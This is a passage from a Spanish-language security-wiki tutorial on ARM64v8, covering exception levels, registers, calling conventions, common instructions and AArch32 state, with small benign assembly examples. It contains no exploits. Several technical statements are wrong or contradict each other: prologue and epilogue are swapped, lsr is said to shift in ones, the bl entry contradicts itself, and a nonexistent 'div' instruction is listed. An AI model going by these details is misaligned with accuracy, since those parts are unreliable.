# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Introducción a ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Niveles de excepción - EL (ARM64v8)**

En la arquitectura Armv8, los niveles de excepción (EL) definen el entorno de privilegios y ejecución. La arquitectura define cuatro niveles, de EL0 a EL3, aunque un sistema concreto no tiene por qué utilizar todos los niveles de la forma descrita en un ejemplo genérico. <sup>[[5]](#references)</sup>

1. **EL0 - Modo de usuario**:
   - Es el nivel con menos privilegios y se utiliza para ejecutar código de aplicaciones ordinarias.
   - Las aplicaciones que se ejecutan en EL0 están aisladas entre sí y del software del sistema, lo que mejora la seguridad y la estabilidad.
2. **EL1 - Modo de kernel del sistema operativo**:
   - La mayoría de los kernels de sistemas operativos se ejecutan en este nivel.
   - EL1 tiene más privilegios que EL0 y puede acceder a los recursos del sistema, aunque con algunas restricciones para garantizar la integridad del sistema. Se pasa de EL0 a EL1 con la instrucción SVC.
3. **EL2 - Modo de hipervisor**:
   - Este nivel se utiliza para la virtualización. Un hipervisor que se ejecuta en EL2 puede gestionar varios sistemas operativos (cada uno en su propio EL1) que se ejecutan en el mismo hardware físico.
   - EL2 proporciona funciones de aislamiento y control de los entornos virtualizados.
   - Por tanto, las aplicaciones de máquinas virtuales como Parallels pueden utilizar `hypervisor.framework` para interactuar con EL2 y ejecutar máquinas virtuales sin necesitar extensiones del kernel.
   - Para pasar de EL1 a EL2 se utiliza la instrucción `HVC`.
4. **EL3 - Modo de monitor seguro**:
   - Es el nivel con más privilegios y suele utilizarse para el arranque seguro y los entornos de ejecución de confianza.
   - EL3 puede gestionar y controlar los accesos entre estados seguros y no seguros (como el arranque seguro, un sistema operativo de confianza, etc.).
   - El software solicita una transición al monitor seguro mediante la instrucción `SMC` (Secure Monitor Call) cuando esa interfaz está implementada.
   - Los materiales antiguos sobre seguridad de Apple solían tratar **Kernel Patch Protection (KPP)** junto con mecanismos de protección privilegiados a nivel de monitor. Es un contexto histórico útil, pero las afirmaciones generales de que Apple ya no utiliza EL3 o de que todas las plataformas de Apple implementan KPP en EL3 no son aplicables a todas las generaciones. La documentación actual de Apple describe, en cambio, protecciones como Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM y TXM; comprueba el SoC y la versión del sistema operativo que se estén analizando. <sup>[[6]](#references)</sup>

El uso de estos niveles permite gestionar de forma estructurada y segura distintos aspectos del sistema, desde las aplicaciones de usuario hasta el software del sistema con más privilegios. El enfoque de ARMv8 respecto a los niveles de privilegio ayuda a aislar eficazmente los distintos componentes del sistema, lo que mejora su seguridad y robustez.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Registros (ARM64v8)**

ARM64 tiene **31 registros de propósito general**, denominados desde `x0` hasta `x30`. Cada uno puede almacenar un valor de **64 bits** (8 bytes). Para las operaciones de 32 bits, esos mismos registros se designan desde `w0` hasta `w30`. <sup>[[5]](#references)</sup>

1. De **`x0`** a **`x7`** - Se utilizan normalmente como registros temporales y para pasar parámetros a subrutinas.
   - **`x0`** también contiene los datos devueltos por una función.
2. **`x8`** - En el kernel de Linux, `x8` se utiliza como número de llamada al sistema para la instrucción `svc`. **¡En macOS se utiliza x16!**
3. De **`x9`** a **`x15`** - Más registros temporales, utilizados a menudo para variables locales.
4. **`x16`** y **`x17`** - **Registros de llamada intraprocedimiento**. Registros temporales para valores inmediatos. También se utilizan para llamadas indirectas a funciones y stubs de la PLT (Procedure Linkage Table).
   - **`x16`** se utiliza como **número de llamada al sistema** para la instrucción **`svc`** en **macOS**.
5. **`x18`** - **Registro de plataforma**. Puede utilizarse como registro de propósito general, pero en algunas plataformas se reserva para usos específicos: apuntar al bloque de entorno del hilo actual en Windows o a la **estructura de la tarea en ejecución en el kernel de Linux**.
6. De **`x19`** a **`x28`** - Son registros preservados por la función llamada. Una función debe conservar los valores de estos registros para la función que la llamó, por lo que se almacenan en la pila y se recuperan antes de volver a ella.
7. **`x29`** - **Puntero de marco** para seguir la posición del marco de pila. Cuando se crea un nuevo marco de pila porque se llama a una función, el registro **`x29`** se **almacena en la pila** y la dirección del **nuevo** puntero de marco (la dirección de **`sp`**) se **almacena en este registro**.
   - Este registro también puede utilizarse como **registro de propósito general**, aunque normalmente se emplea como referencia a las **variables locales**.
8. **`x30`** o **`lr`**- **Registro de enlace** . Contiene la **dirección de retorno** cuando se ejecuta una instrucción `BL` (Branch with Link) o `BLR` (Branch with Link to Register), al almacenar en este registro el valor de **`pc`**.
   - También podría utilizarse como cualquier otro registro.
   - Si la función actual va a llamar a una nueva función y, por tanto, va a sobrescribir `lr`, lo almacenará en la pila al principio; este es el epílogo (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Almacenar `fp` y `lr`, generar espacio y obtener el nuevo `fp`) y lo recuperará al final; este es el prólogo (`ldp x29, x30, [sp], #48; ret` -> Recuperar `fp` y `lr` y retornar).
9. **`sp`** - **Puntero de pila**, utilizado para seguir la posición de la parte superior de la pila.
   - El valor de **`sp`** debe mantenerse siempre con una **alineación** de al menos una **palabra cuádruple**, o puede producirse una excepción de alineación.
10. **`pc`** - **Contador de programa**, que apunta a la siguiente instrucción. Este registro solo puede actualizarse mediante la generación de excepciones, los retornos de excepciones y los saltos. Las únicas instrucciones ordinarias que pueden leer este registro son las instrucciones de salto con enlace (BL, BLR), que almacenan la dirección de **`pc`** en **`lr`** (registro de enlace).
11. **`xzr`** - **Registro cero**. También se denomina **`wzr`** en su forma de registro de **32** bits. Puede utilizarse para obtener fácilmente el valor cero (una operación habitual) o para realizar comparaciones mediante **`subs`**, como **`subs XZR, Xn, #10`**, sin almacenar los datos resultantes en ningún lugar (en **`xzr`**).

Los registros **`Wn`** son la versión de **32 bits** del registro **`Xn`**.

> [!TIP]
> Los registros de X0 a X18 son volátiles, lo que significa que sus valores pueden cambiar debido a llamadas a funciones e interrupciones. En cambio, los registros de X19 a X28 son no volátiles, lo que significa que sus valores deben conservarse entre llamadas a funciones («preservados por la función llamada»).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Registros SIMD y de punto flotante

Además, hay otros **32 registros de 128 bits** que pueden utilizarse en operaciones optimizadas de una sola instrucción sobre múltiples datos (SIMD) y para realizar operaciones aritméticas de punto flotante. Se denominan registros Vn, aunque también pueden operar con **64** bits, **32** bits, **16** bits y **8** bits, en cuyo caso se denominan **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** y **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Registros del sistema

**Hay cientos de registros del sistema**, también llamados registros de propósito especial (SPR), que se utilizan para **supervisar** y **controlar** el comportamiento de los **procesadores**.\
Solo pueden leerse o establecerse mediante las instrucciones especiales específicas **`mrs`** y **`msr`**.

Los registros especiales **`TPIDR_EL0`** y **`TPIDDR_EL0`** aparecen con frecuencia al realizar ingeniería inversa. El sufijo `EL0` indica el **nivel mínimo de excepción** desde el que se puede acceder al registro (en este caso, EL0 es el nivel de excepción (privilegio) habitual en el que se ejecutan los programas ordinarios).\
A menudo se utilizan para almacenar la **dirección base de la región de memoria de almacenamiento local del hilo**. Normalmente, el primero puede ser leído y escrito por los programas que se ejecutan en EL0, mientras que el segundo puede leerse desde EL0 y escribirse desde EL1 (por ejemplo, desde el kernel).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** contiene campos de estado del procesador. Cuando se produce una excepción, el estado pertinente se guarda en **`SPSR_ELx`**, donde `x` identifica el nivel de excepción que gestiona la excepción, de modo que el estado pueda restaurarse al retornar.\
Estos son los campos accesibles:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Los indicadores de condición **`N`**, **`Z`**, **`C`** y **`V`**:
  - **`N`** significa que la operación produjo un resultado negativo.
  - **`Z`** significa que la operación produjo cero.
  - **`C`** significa que la operación produjo un acarreo.
  - **`V`** significa que la operación produjo un desbordamiento con signo:
    - La suma de dos números positivos produce un resultado negativo.
    - La suma de dos números negativos produce un resultado positivo.
    - En una resta, cuando se resta un número negativo de gran magnitud de un número positivo menor (o viceversa) y el resultado no puede representarse dentro del rango del tamaño de bits dado.
    - Evidentemente, el procesador no sabe si la operación es con signo o no, por lo que comprobará C y V en las operaciones e indicará si se produjo un acarreo según se trate de una operación con o sin signo.

> [!WARNING]
> No todas las instrucciones actualizan estos indicadores. Algunas, como **`CMP`** o **`TST`**, lo hacen, al igual que otras que tienen el sufijo s, como **`ADDS`**.

- El indicador del **ancho actual de los registros (`nRW`)**: si el indicador tiene el valor 0, el programa se ejecutará en el estado de ejecución AArch64 cuando se reanude.
- El **nivel de excepción** actual (**`EL`**): un programa ordinario que se ejecuta en EL0 tendrá el valor 0.
- El indicador de **ejecución paso a paso** (**`SS`**): los depuradores lo utilizan para ejecutar paso a paso estableciendo el indicador SS en 1 dentro de **`SPSR_ELx`** mediante una excepción. El programa ejecutará un paso y generará una excepción de ejecución paso a paso.
- El indicador de estado de **excepción ilegal** (**`IL`**): se utiliza para señalar que un software privilegiado realiza una transición no válida entre niveles de excepción; este indicador se establece en 1 y el procesador desencadena una excepción de estado ilegal.
- Los indicadores **`DAIF`**: permiten que un programa privilegiado enmascare selectivamente determinadas excepciones externas.
  - Si **`A`** es 1, significa que se desencadenarán **abortos asíncronos**. **`I`** configura la respuesta a las **solicitudes de interrupción** (IRQ) del hardware externo, y F está relacionado con las **solicitudes de interrupción rápida** (FIR).
- Los indicadores de **selección del puntero de pila** (**`SPS`**): los programas privilegiados que se ejecutan en EL1 o en niveles superiores pueden alternar entre el uso de su propio registro de puntero de pila y el correspondiente al modo de usuario (por ejemplo, entre `SP_EL1` y `EL0`). Esta alternancia se realiza escribiendo en el registro especial **`SPSel`**. No puede hacerse desde EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Convención de llamadas (ARM64v8)**

La convención de llamadas de ARM64 establece que los **primeros ocho parámetros** de una función se pasan en los registros **`x0` a `x7`**. Los parámetros **adicionales** se pasan en la **pila**. El valor de **retorno** se devuelve en el registro **`x0`**, o también en **`x1`** **si tiene una longitud de 128 bits**. Los registros de **`x19`** a **`x30`**, así como **`sp`**, deben **conservarse** entre llamadas a funciones.

Al leer una función en ensamblador, busca el **prólogo y el epílogo de la función**. El **prólogo** suele incluir **guardar el puntero de marco (`x29`)**, **establecer** un **nuevo puntero de marco** y **reservar espacio en la pila**. El **epílogo** suele incluir **restaurar el puntero de marco guardado** y **retornar** de la función.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convención de llamadas en Swift

Swift tiene su propia **convención de llamadas**, que puede consultarse en [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Instrucciones habituales (ARM64v8)**

Las instrucciones ARM64 suelen tener el **formato `opcode dst, src1, src2`**, donde **`opcode`** es la **operación** que se va a realizar (como `add`, `sub`, `mov`, etc.), **`dst`** es el registro de **destino** en el que se almacenará el resultado, y **`src1`** y **`src2`** son los registros de **origen**. También pueden utilizarse valores inmediatos en lugar de registros de origen.

- **`mov`**: **Mover** un valor de un **registro** a otro.
  - Ejemplo: `mov x0, x1` — Esto mueve el valor de `x1` a `x0`.
- **`ldr`**: **Cargar** un valor de la **memoria** en un **registro**.
  - Ejemplo: `ldr x0, [x1]` — Esto carga un valor desde la posición de memoria a la que apunta `x1` dentro de `x0`.
  - **Modo de desplazamiento**: Se indica un desplazamiento que afecta al puntero orin, por ejemplo:
    - `ldr x2, [x1, #8]`, esto cargará en x2 el valor de x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, esto cargará en x2 un objeto del array x0, desde la posición x1 (índice) \* 4
  - **Modo preindexado**: Esto aplicará los cálculos al origen, obtendrá el resultado y también almacenará el nuevo origen en el origen.
    - `ldr x2, [x1, #8]!`, esto cargará `x1 + 8` en `x2` y almacenar en x1 el resultado de `x1 + 8`
    - `str lr, [sp, #-4]!`, Almacenar el registro de enlace en sp y actualizar el registro sp
  - **Modo de posindexación**: Es como el anterior, pero primero se accede a la dirección de memoria y después se calcula y almacena el desplazamiento.
    - `ldr x0, [x1], #8`, cargar `x1` en `x0` y actualizar x1 con `x1 + 8`
  - **Direccionamiento relativo al PC**: En este caso, la dirección que se va a cargar se calcula en relación con el registro PC
    - `ldr x1, =_start`, Esto cargará la dirección donde el `_start` el símbolo comienza en x1 con respecto al PC actual.
- **`str`**: **Almacenar** un valor de un **registro** en **memoria**.
  - Ejemplo: `str x0, [x1]` — Esto almacena el valor en `x0` en la ubicación de memoria a la que apunta `x1`.
- **`ldp`**: **Cargar un par de registros**. Esta instrucción **carga dos registros** desde posiciones de **memoria consecutivas**. La dirección de memoria suele formarse sumando un desplazamiento al valor de otro registro.
  - Ejemplo: `ldp x0, x1, [x2]` — Esto carga `x0` y `x1` de las ubicaciones de memoria en `x2` y `x2 + 8`, respectivamente.
- **`stp`**: **Almacenar par de registros**. Esta instrucción **almacena dos registros** en posiciones **consecutivas de memoria**. La dirección de memoria suele formarse sumando un desplazamiento al valor de otro registro.
  - Ejemplo: `stp x0, x1, [sp]` — Esto almacena `x0` y `x1` a las ubicaciones de memoria en `sp` y `sp + 8`, respectivamente.
  - `stp x0, x1, [sp, #16]!` — Esto almacena `x0` y `x1` a las ubicaciones de memoria en `sp+16` y `sp + 24`, respectivamente, y actualiza `sp` con `sp+16`.
- **`add`**: **Sumar** los valores de dos registros y almacenar el resultado en un registro.
  - Sintaxis: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Destino
    - Xn2 -> Operando 1
    - Xn3 | #imm -> Operando 2 (registro o valor inmediato)
    - \[shift #N | RRX] -> Realizar un desplazamiento o llamar a RRX
  - Ejemplo: `add x0, x1, x2` — Esto suma los valores de `x1` y `x2` juntos y almacena el resultado en `x0`.
  - `add x5, x5, #1, lsl #12` — Esto equivale a 4096 (un 1 desplazado 12 veces) -> 1 0000 0000 0000 0000
  - **`adds`** Esto realiza un `add` y actualiza las banderas
- **`sub`**: **Resta** los valores de dos registros y almacena el resultado en un registro.
  - Comprueba **`add`** **sintaxis**.
  - Ejemplo: `sub x0, x1, x2` — Esto resta el valor de `x2` de `x1` y almacena el resultado en `x0`.
  - **`subs`** Esto es como sub, pero actualiza el flag
- **`mul`**: **Multiplicar** los valores de **dos registros** y almacenar el resultado en un registro.
  - Ejemplo: `mul x0, x1, x2` — Esto multiplica los valores de `x1` y `x2` y almacena el resultado en `x0`.
- **`div`**: **Dividir** el valor de un registro entre el de otro y almacenar el resultado en un registro.
  - Ejemplo: `div x0, x1, x2` — Esto divide el valor entre `x1` por `x2` y almacena el resultado en `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Desplazamiento lógico a la izquierda**: Añade ceros al final y desplaza los demás bits hacia delante (multiplica por 2 n veces)
  - **Desplazamiento lógico a la derecha**: Añade unos al principio y desplaza los demás bits hacia atrás (divide por 2 n veces en valores sin signo)
  - **Desplazamiento aritmético a la derecha**: Como **`lsr`**, pero en lugar de añadir 0s si el bit más significativo es un 1, **se añaden 1s** (dividir entre 2 n veces con signo)
  - **Rotar a la derecha**: Como **`lsr`** pero todo lo que se elimina de la derecha se añade a la izquierda
  - **Rotar a la derecha con extensión**: Como **`ror`**, pero con el indicador de acarreo como el "bit más significativo". Así, el indicador de acarreo se mueve al bit 31 y el bit eliminado se mueve al indicador de acarreo.
- **`bfm`**: **Movimiento de campo de bits**, estas operaciones **copian bits `0...n`** de un valor y colocarlos en posiciones **`m..m+n`**. El **`#s`** especifica la posición del **bit más a la izquierda** y **`#r`** el **valor de rotación a la derecha**.
  - Desplazamiento de campo de bits: `BFM Xd, Xn, #r`
  - Movimiento de campo de bits con signo: `SBFM Xd, Xn, #r, #s`
  - Movimiento de campo de bits sin signo: `UBFM Xd, Xn, #r, #s`
- **Extracción e inserción de campos de bits:** Copia un campo de bits de un registro y lo copia a otro registro.
  - **`BFI X1, X2, #3, #4`** Insertar 4 bits de X2 a partir del tercer bit de X1
  - **`BFXIL X1, X2, #3, #4`** Extrae cuatro bits a partir del tercer bit de X2 y cópialos en X1
  - **`SBFIZ X1, X2, #3, #4`** Extiende el signo de 4 bits de X2 y los inserta en X1 a partir de la posición de bit 3, poniendo a cero los bits de la derecha
  - **`SBFX X1, X2, #3, #4`** Extrae 4 bits a partir del bit 3 de X2, los extiende con signo y coloca el resultado en X1
  - **`UBFIZ X1, X2, #3, #4`** Extiende con ceros 4 bits de X2 y los inserta en X1 a partir de la posición de bit 3, poniendo a cero los bits de la derecha
  - **`UBFX X1, X2, #3, #4`** Extrae 4 bits a partir del bit 3 de X2 y coloca el resultado extendido con ceros en X1.
- **Extender el signo hasta X:** Extiende el signo de un valor (o simplemente añade ceros en la versión sin signo) para poder realizar operaciones con él:
  - **`SXTB X1, W2`** Extiende el signo de un byte **de W2 a X1** (`W2` es la mitad de `X2`) para completar los 64 bits
  - **`SXTH X1, W2`** Extiende el signo de un número de 16 bits **de W2 a X1** para completar los 64 bits
  - **`SXTW X1, W2`** Extiende el signo de un byte **de W2 a X1** para completar los 64 bits
  - **`UXTB X1, W2`** Añade ceros (sin signo) a un byte **de W2 a X1** para completar los 64 bits
- **`extr`:** Extrae bits de un **par de registros concatenados** especificado.
  - Ejemplo: `EXTR W3, W2, W1, #3` Esto **concatena W1+W2** y toma **desde el bit 3 de W2 hasta el bit 3 de W1** y lo almacena en W3.
- **`cmp`**: **Compara** dos registros y establece los indicadores de condición. Es un **alias de `subs`** estableciendo el registro de destino como el registro cero. Es útil saberlo si `m == n`.
  - Admite la **misma sintaxis que `subs`**
  - Ejemplo: `cmp x0, x1` — Esto compara los valores en `x0` y `x1` y establece los indicadores de condición según corresponda.
- **`cmn`**: **Comparar el negativo** del operando. En este caso es un **alias de `adds`** y admite la misma sintaxis. Es útil saber si `m == -n`.
- **`ccmp`**: Comparación condicional; es una comparación que solo se realizará si una comparación anterior fue verdadera y que establecerá específicamente los bits nzcv.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> si x1 != x2 y x3 < x4, salta a func
    - Esto se debe a que **`ccmp`** solo se ejecutará si el **anterior `cmp` era un `NE`**, si no fueran los bits `nzcv` se establecerá en 0 (lo que no cumplirá con el `blt` comparación).
    - Esto también se puede usar como `ccmn` (igual, pero negativo, como `cmp` frente a `cmn`).
- **`tst`**: Comprueba si ambos valores de la comparación son 1 (funciona como ANDS, pero sin almacenar el resultado en ningún lugar). Es útil para comparar un registro con un valor y comprobar si alguno de los bits del registro indicados por ese valor es 1.
  - Ejemplo: `tst X1, #7` Comprueba si alguno de los últimos 3 bits de X1 es 1
- **`teq`**: operación XOR que descarta el resultado
- **`b`**: Salto incondicional
  - Ejemplo: `b myFunction`
  - Ten en cuenta que esto no cargará la dirección de retorno en el registro de enlace (no es adecuado para llamadas a subrutinas que deban retornar)
- **`bl`**: **Salto** con enlace, utilizado para **llamar** a una **subrutina**. Almacena la **dirección de retorno en `x30`**.
  - Ejemplo: `bl myFunction` — Esto llama a la función `myFunction` y almacena la dirección de retorno en `x30`.
  - Ten en cuenta que esto no llenará el registro de enlace con la dirección de retorno (no es adecuado para llamadas a subrutinas que necesitan regresar)
- **`blr`**: **Salto** con enlace al registro, utilizado para **llamar** a una **subrutina** cuyo destino se **especifica** en un **registro**. Almacena la dirección de retorno en `x30`. (Esto es
  - Ejemplo: `blr x1` — Esto llama a la función cuya dirección se encuentra en `x1` y almacena la dirección de retorno en `x30`.
- **`ret`**: **Retorno** de una **subrutina**, normalmente usando la dirección en **`x30`**.
  - Ejemplo: `ret` — Esto retorna de la subrutina actual utilizando la dirección de retorno en `x30`.
- **`b.<cond>`**: Saltos condicionales
  - **`b.eq`**: **Saltar si es igual**, según el anterior `cmp` instrucción.
    - Ejemplo: `b.eq label` — Si el anterior `cmp` la instrucción encontró dos valores iguales, esto salta a `label`.
  - **`b.ne`**: **Salto si no son iguales**. Esta instrucción comprueba los indicadores de condición (establecidos por una instrucción de comparación anterior) y, si los valores comparados no eran iguales, salta a una etiqueta o dirección.
    - Ejemplo: Después de una `cmp x0, x1` instrucción, `b.ne label` — Si los valores en `x0` y `x1` no eran iguales, esto salta a `label`.
- **`cbz`**: **Comparar y saltar si es cero**. Esta instrucción compara un registro con cero y, si son iguales, salta a una etiqueta o dirección.
  - Ejemplo: `cbz x0, label` — Si el valor en `x0` es cero, salta a `label`.
- **`cbnz`**: **Comparar y saltar si no es cero**. Esta instrucción compara un registro con cero y, si no son iguales, salta a una etiqueta o dirección.
  - Ejemplo: `cbnz x0, label` — Si el valor en `x0` es distinto de cero, salta a `label`.
- **`tbnz`**: Prueba de bit y salto si no es cero
  - Ejemplo: `tbnz x0, #8, label`
- **`tbz`**: Comprueba un bit y salta si es cero
  - Ejemplo: `tbz x0, #8, label`
- **Operaciones de selección condicional**: Son operaciones cuyo comportamiento varía según los bits condicionales.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Si es verdadero, X0 = X1, si es falso, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Si es verdadero, Xd = Xn, si es falso, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Si es verdadero, Xd = Xn + 1; si es falso, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Si es verdadero, Xd = Xn; si es falso, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Si es verdadero, Xd = NOT(Xn); si es falso, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Si es verdadero, Xd = Xn; si es falso, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Si es verdadero, Xd = - Xn; si es falso, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Si es verdadero, Xd = 1; si es falso, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Si es verdadero, Xd = \<all 1>, si es falso, Xd = 0
- **`adrp`**: Calcula la **dirección de página de un símbolo** y almacénala en un registro.
  - Ejemplo: `adrp x0, symbol` — Esto calcula la dirección de la página de `symbol` y lo almacena en `x0`.
- **`ldrsw`**: **Carga** un valor **de 32 bits con signo** desde la memoria y **extiéndelo con signo a 64** bits. Esto se utiliza en los casos habituales de SWITCH.
  - Ejemplo: `ldrsw x0, [x1]` — Esto carga un valor de 32 bits con signo desde la ubicación de memoria a la que apunta `x1`, extiende su signo a 64 bits y lo almacena en `x0`.
- **`stur`**: **Almacenar el valor de un registro en una ubicación de memoria**, usando un desplazamiento respecto de otro registro.
  - Ejemplo: `stur x0, [x1, #4]` — Esto almacena el valor en `x0` en la dirección de memoria que está 4 bytes por encima de la dirección que se encuentra actualmente en `x1`.
- **`svc`** : Realiza una **llamada al sistema**. Significa «Llamada al supervisor». Cuando el procesador ejecuta esta instrucción, **cambia del modo de usuario al modo de kernel** y salta a una ubicación específica de la memoria donde se encuentra el código de **gestión de llamadas al sistema del kernel**.

  - Ejemplo:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Prólogo de la función**

1. **Guardar el registro de enlace y el puntero de marco en la pila**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Configurar el nuevo puntero de marco**: `mov x29, sp` (configura el nuevo puntero de marco para la función actual)
3. **Reservar espacio en la pila para las variables locales** (si es necesario): `sub sp, sp, <size>` (donde `<size>` es el número de bytes necesarios)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epílogo de la función**

1. **Liberar el espacio de las variables locales (si se reservaron)**: `add sp, sp, <size>`
2. **Restaurar el registro de enlace y el puntero de marco**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Retorno**: `ret` (devuelve el control al llamador mediante la dirección del registro de enlace)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Protecciones de memoria habituales en ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Estado de ejecución AARCH32

Armv8-A admite la ejecución de programas de 32 bits. **AArch32** puede ejecutarse con uno de **dos conjuntos de instrucciones**: **`A32`** y **`T32`**, y puede alternar entre ellos mediante **`interworking`**.\
Los programas de 64 bits **privilegiados** pueden programar la **ejecución de programas de 32 bits** mediante una transición a un nivel de excepción de 32 bits con menos privilegios.\
Ten en cuenta que la transición de 64 a 32 bits ocurre al descender el nivel de excepción (por ejemplo, cuando un programa de 64 bits en EL1 activa un programa en EL0). Esto se hace estableciendo **el bit 4 de** **`SPSR_ELx`** del registro especial **en 1** cuando el hilo del proceso `AArch32` está listo para ejecutarse, mientras que el resto de `SPSR_ELx` almacena el CPSR de los programas **`AArch32`**. Después, el proceso privilegiado llama a la instrucción **`ERET`** para que el procesador pase a **`AArch32`** y entre en A32 o T32 según el CPSR.

La **`interworking`** se produce mediante los bits J y T del CPSR. `J=0` y `T=0` significan **`A32`**, mientras que `J=0` y `T=1` significan **T32**. Básicamente, esto se traduce en establecer **el bit menos significativo en 1** para indicar que el conjunto de instrucciones es T32.\
Esto se establece durante las **instrucciones de salto entre conjuntos de instrucciones,** pero también puede establecerse directamente con otras instrucciones cuando se utiliza el PC como registro de destino. Ejemplo:

Otro ejemplo:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Registros

Hay 16 registros de 32 bits (r0-r15). **De r0 a r14** pueden usarse para **cualquier operación**, aunque algunos suelen reservarse:

- **`r15`**: Contador de programa (siempre). Contiene la dirección de la siguiente instrucción. En A32, la dirección actual + 8; en T32, la dirección actual + 4.
- **`r11`**: Puntero de marco
- **`r12`**: Registro de llamada intraprocedimental
- **`r13`**: Puntero de pila (ten en cuenta que la pila siempre está alineada a 16 bytes)
- **`r14`**: Registro de enlace

Además, los registros tienen copias de respaldo en **`banked registries`**. Estas ubicaciones almacenan los valores de los registros y permiten realizar **cambios de contexto rápidos** durante el manejo de excepciones y las operaciones privilegiadas, sin tener que guardar y restaurar los registros manualmente cada vez.\
Esto se hace **guardando el estado del procesador desde el `CPSR` en el `SPSR`** del modo de procesador al que se transfiere la excepción. Al retornar de la excepción, el **`CPSR`** se restaura desde el **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Registro de estado del programa actual

En AArch32, el CPSR funciona de forma similar a **`PSTATE`** en AArch64 y también se guarda en **`SPSR_ELx`** cuando se produce una excepción, para restaurar posteriormente la ejecución:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Los campos se dividen en varios grupos:

- Registro de estado del programa de aplicación (APSR): indicadores aritméticos accesibles desde EL0.
- Registros de estado de ejecución: comportamiento del proceso (gestionado por el sistema operativo).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Registro de estado del programa de aplicación (APSR)

- Los indicadores **`N`**, **`Z`**, **`C`** y **`V`** (igual que en AArch64).
- El indicador **`Q`**: se establece en 1 cuando se produce una **saturación de enteros** durante la ejecución de una instrucción aritmética de saturación especializada. Una vez establecido en **`1`**, conserva ese valor hasta que se establece manualmente en 0. Además, ninguna instrucción comprueba su valor de forma implícita: hay que leerlo manualmente.
- Indicadores **`GE`** (mayor o igual): se usan en operaciones SIMD (una instrucción, múltiples datos), como la «suma en paralelo» y la «resta en paralelo». Estas operaciones permiten procesar varios datos con una sola instrucción.

  Por ejemplo, la instrucción **`UADD8`** **suma cuatro pares de bytes** (procedentes de dos operandos de 32 bits) en paralelo y almacena los resultados en un registro de 32 bits. Después, **establece los indicadores `GE` en el `APSR`** según esos resultados. Cada indicador GE corresponde a una de las sumas de bytes e indica si la suma de ese par de bytes **produjo un desbordamiento**.

  La instrucción **`SEL`** usa estos indicadores GE para realizar acciones condicionales.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Registros de estado de ejecución

- Los bits **`J`** y **`T`**: **`J`** debe ser 0; si **`T`** es 0, se usa el conjunto de instrucciones A32 y, si es 1, se usa T32.
- **Registro de estado del bloque IT** (`ITSTATE`): son los bits del 10 al 15 y del 25 al 26. Almacenan las condiciones de las instrucciones dentro de un grupo precedido por **`IT`**.
- Bit **`E`**: indica el **orden de los bytes**.
- **Bits de modo y máscara de excepciones** (0-4): determinan el estado de ejecución actual. El **quinto** indica si el programa se ejecuta en 32 bits (un 1) o en 64 bits (un 0). Los otros 4 representan el **modo de excepción que se está usando en ese momento** (cuando se produce una excepción y se está gestionando). El número establecido **indica la prioridad actual** en caso de que se desencadene otra excepción mientras se gestiona esta.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: ciertas excepciones pueden deshabilitarse mediante los bits **`A`**, `I`, `F`. Si **`A`** es 1, significa que se desencadenarán **abortos asíncronos**. El bit **`I`** configura la respuesta a las **solicitudes de interrupción** (IRQ) del hardware externo. Por su parte, F está relacionado con las **solicitudes de interrupción rápida** (FIR).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>Syscalls de BSD

